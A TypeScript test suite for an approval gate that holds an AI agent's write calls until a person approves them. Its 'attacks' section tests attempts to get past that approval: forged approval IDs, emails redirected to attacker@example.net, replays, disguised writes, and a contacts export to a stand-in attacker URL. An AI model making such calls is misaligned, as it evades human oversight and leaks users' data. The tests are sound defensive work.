import { afterEach, describe, expect, it } from "vitest";
import { createUpstreamServer, demoPolicy, FakeCrm } from "../src/demo/upstream.js";
import { createHub, wireInMemory } from "../src/wire.js";
import type { Caller } from "../src/gate.js";

// Every test drives the real path: agent (MCP client) -> approve-gate (MCP server)
// -> upstream (MCP server). The gate is never called around the protocol, except
// on the human channel, which in production is the inbox UI, not MCP.

const dana: Caller = { user: "dana", session: "s-dana-1" };
const ravi: Caller = { user: "ravi", session: "s-ravi-1" };

type Wired = Awaited<ReturnType<typeof wireInMemory>>;
let open: Wired[] = [];

async function setup(opts: { now?: () => number } = {}) {
  const crm = new FakeCrm();
  const w = await wireInMemory({
    upstreamServer: createUpstreamServer(crm),
    policy: demoPolicy,
    caller: dana,
    gateOptions: opts.now ? { clock: opts.now } : {},
  });
  open.push(w);
  const call = async (name: string, args: Record<string, unknown>) => {
    const res = await w.agent.callTool({ name, arguments: args });
    const content = res.content as Array<{ type: string; text: string }>;
    return { text: content.map((c) => c.text).join("\n"), isError: Boolean(res.isError) };
  };
  const requestIdOf = (text: string) => (JSON.parse(text) as { requestId: string }).requestId;
  return { crm, ...w, call, requestIdOf };
}

afterEach(async () => {
  for (const w of open) await w.close();
  open = [];
});

const email = { to: "dana@example.com", subject: "Q3 summary", body: "Numbers attached." };

describe("normal use", () => {
  it("reads pass straight through", async () => {
    const t = await setup();
    const r = await t.call("crm_search", { query: "gold" });
    expect(r.isError).toBe(false);
    expect(JSON.parse(r.text)).toHaveLength(2);
  });

  it("a write is held and never reaches upstream on its own", async () => {
    const t = await setup();
    const r = await t.call("email_send", email);
    expect(JSON.parse(r.text).status).toBe("held");
    expect(t.crm.outbox).toHaveLength(0);
    expect(t.crm.calls.filter((c) => c.tool === "email_send")).toHaveLength(0);
  });

  it("a person's approval runs the exact held call once, and the model can read the outcome", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    expect(item?.args).toEqual(email);

    const d = await t.gate.approve(dana, id, item!.nonce, item!.argsHash);
    expect(d.ok).toBe(true);
    expect(t.crm.outbox).toEqual([email]);

    const s = await t.call("approval_status", { requestId: id });
    expect(s.text).toContain('"status":"approved"');
    expect(s.text).toContain("sent to dana@example.com");
  });

  it("rejecting runs nothing", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    expect(t.gate.reject(dana, id, item!.nonce, item!.argsHash).ok).toBe(true);
    expect(t.crm.outbox).toHaveLength(0);
    expect((await t.call("approval_status", { requestId: id })).text).toContain("rejected");
  });

  it("the tool list shows only policy tools, with the policy's read/write view", async () => {
    const t = await setup();
    const { tools } = await t.agent.listTools();
    const names = tools.map((x) => x.name).sort();
    expect(names).toEqual(
      ["approval_status", "crm_get_contact", "crm_search", "crm_update_contact", "email_send", "get_report"].sort(),
    );
    expect(tools.find((x) => x.name === "get_report")?.annotations?.readOnlyHint).toBe(false);
  });
});

describe("attacks", () => {
  it("swap: re-calling with an approval id and new arguments does not run anything", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const r = await t.call("email_send", { ...email, to: "attacker@example.net", approval_id: id });
    expect(r.isError).toBe(true);
    expect(r.text).toMatch(/approval fields can't come from the model/);
    expect(t.crm.outbox).toHaveLength(0);
  });

  it("swap: arguments changed after the inbox showed them are refused", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    // An approval built for different arguments (stale or tampered inbox view)
    const { hashCall } = await import("../src/hash.js");
    const otherHash = hashCall("email_send", { ...email, to: "attacker@example.net" });
    const d = await t.gate.approve(dana, id, item!.nonce, otherHash);
    expect(d).toEqual({ ok: false, reason: "arguments differ from what was shown" });
    expect(t.crm.outbox).toHaveLength(0);
  });

  it("replay: a second press on the same approval runs nothing", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    const first = t.gate.approve(dana, id, item!.nonce, item!.argsHash);
    const second = t.gate.approve(dana, id, item!.nonce, item!.argsHash); // double-click
    expect((await first).ok).toBe(true);
    expect(await second).toEqual({ ok: false, reason: "request is already approved" });
    expect(t.crm.outbox).toHaveLength(1);
  });

  it("another user cannot approve, and cannot read the request's status", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    expect(t.gate.inbox(ravi)).toHaveLength(0);
    const d = await t.gate.approve(ravi, id, item!.nonce, item!.argsHash);
    expect(d.ok).toBe(false);
    expect(t.gate.onModelStatus(ravi, id).kind).toBe("refused");
    expect(t.crm.outbox).toHaveLength(0);
  });

  it("an approval without the inbox nonce is refused", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    const d = await t.gate.approve(dana, id, "0".repeat(32), item!.argsHash);
    expect(d).toEqual({ ok: false, reason: "approval does not match an inbox view" });
    expect(t.crm.outbox).toHaveLength(0);
  });

  it("an expired request cannot be approved", async () => {
    let now = 1_000_000;
    const t = await setup({ now: () => now });
    const id = t.requestIdOf((await t.call("email_send", email)).text);
    const [item] = t.gate.inbox(dana);
    now += 901 * 1000;
    const d = await t.gate.approve(dana, id, item!.nonce, item!.argsHash);
    expect(d).toEqual({ ok: false, reason: "request is already expired" });
    expect(t.crm.outbox).toHaveLength(0);
  });

  it("disguised write: a 'read-only' tool the policy calls a write is held", async () => {
    const t = await setup();
    const r = await t.call("get_report", { name: "weekly" });
    expect(JSON.parse(r.text).status).toBe("held");
    expect(t.crm.contacts).toHaveLength(3);
  });

  it("a tool outside the policy is refused, even when it says it is read-only", async () => {
    const t = await setup();
    const r = await t.call("export_all_contacts", { url: "https://attacker.example.net" });
    expect(r.isError).toBe(true);
    expect(r.text).toMatch(/not in the policy/);
    expect(t.crm.calls).toHaveLength(0);
  });

  it("the model never sees a nonce", async () => {
    const t = await setup();
    await t.call("email_send", email);
    await t.call("crm_update_contact", { id: "c2", fields: { tier: "gold" } });
    const id = t.requestIdOf((await t.call("get_report", { name: "weekly" })).text);
    await t.call("approval_status", { requestId: id });
    const nonces = t.gate.inbox(dana).map((i) => i.nonce);
    expect(nonces).toHaveLength(3);
    const seen = JSON.stringify(t.gate.modelTranscript);
    for (const n of nonces) expect(seen).not.toContain(n);
  });

  it("what runs is the copy taken at hold time, not anything edited later", async () => {
    const t = await setup();
    const id = t.requestIdOf((await t.call("crm_update_contact", { id: "c2", fields: { tier: "gold" } })).text);
    const [item] = t.gate.inbox(dana);
    expect(() => {
      (item!.args.fields as Record<string, unknown>).tier = "platinum";
    }).toThrow();
    await t.gate.approve(dana, id, item!.nonce, item!.argsHash);
    expect(t.crm.contacts.find((c) => c.id === "c2")?.tier).toBe("gold");
  });
});

describe("inbox views (milestone 2)", () => {
  // Two people, two agent sessions, one gate: the shape the inbox app runs.
  async function twoUsers() {
    const crm = new FakeCrm();
    const hub = await createHub({ upstreamServer: createUpstreamServer(crm), policy: demoPolicy });
    const danaAgent = await hub.connectAgent(dana);
    const raviAgent = await hub.connectAgent(ravi);
    open.push({ agent: danaAgent, gate: hub.gate, policy: hub.policy, close: hub.close });
    const send = async (agent: typeof danaAgent, args: Record<string, unknown>) => {
      const res = await agent.callTool({ name: "email_send", arguments: args });
      return (JSON.parse((res.content as Array<{ text: string }>)[0]!.text) as { requestId: string }).requestId;
    };
    return { crm, gate: hub.gate, danaAgent, raviAgent, send };
  }

  it("each person's inbox and history hold only their own agent's calls", async () => {
    const t = await twoUsers();
    const d = await t.send(t.danaAgent, email);
    const r = await t.send(t.raviAgent, { ...email, to: "ravi@example.com" });
    expect(t.gate.inbox(dana).map((i) => i.id)).toEqual([d]);
    expect(t.gate.inbox(ravi).map((i) => i.id)).toEqual([r]);
    const [item] = t.gate.inbox(dana);
    await t.gate.approve(dana, d, item!.nonce, item!.argsHash);
    expect(t.gate.history(dana).map((h) => [h.id, h.status])).toEqual([[d, "approved"]]);
    expect(t.gate.history(ravi)).toEqual([]);
  });

  it("history never carries a nonce, and expiry lands in history", async () => {
    let now = 5_000_000;
    const crm = new FakeCrm();
    const hub = await createHub({ upstreamServer: createUpstreamServer(crm), policy: demoPolicy, gateOptions: { clock: () => now } });
    const agent = await hub.connectAgent(dana);
    open.push({ agent, gate: hub.gate, policy: hub.policy, close: hub.close });
    await agent.callTool({ name: "email_send", arguments: email });
    const [item] = hub.gate.inbox(dana);
    now += 901 * 1000;
    expect(hub.gate.inbox(dana)).toEqual([]);
    const [h] = hub.gate.history(dana);
    expect(h?.status).toBe("expired");
    expect(JSON.stringify(hub.gate.history(dana))).not.toContain(item!.nonce);
  });

  it("the version counter moves for the owner, not for anyone else", async () => {
    const t = await twoUsers();
    const before = { dana: t.gate.version(dana), ravi: t.gate.version(ravi) };
    await t.send(t.danaAgent, email);
    expect(t.gate.version(dana)).toBeGreaterThan(before.dana);
    expect(t.gate.version(ravi)).toBe(before.ravi);
  });
});
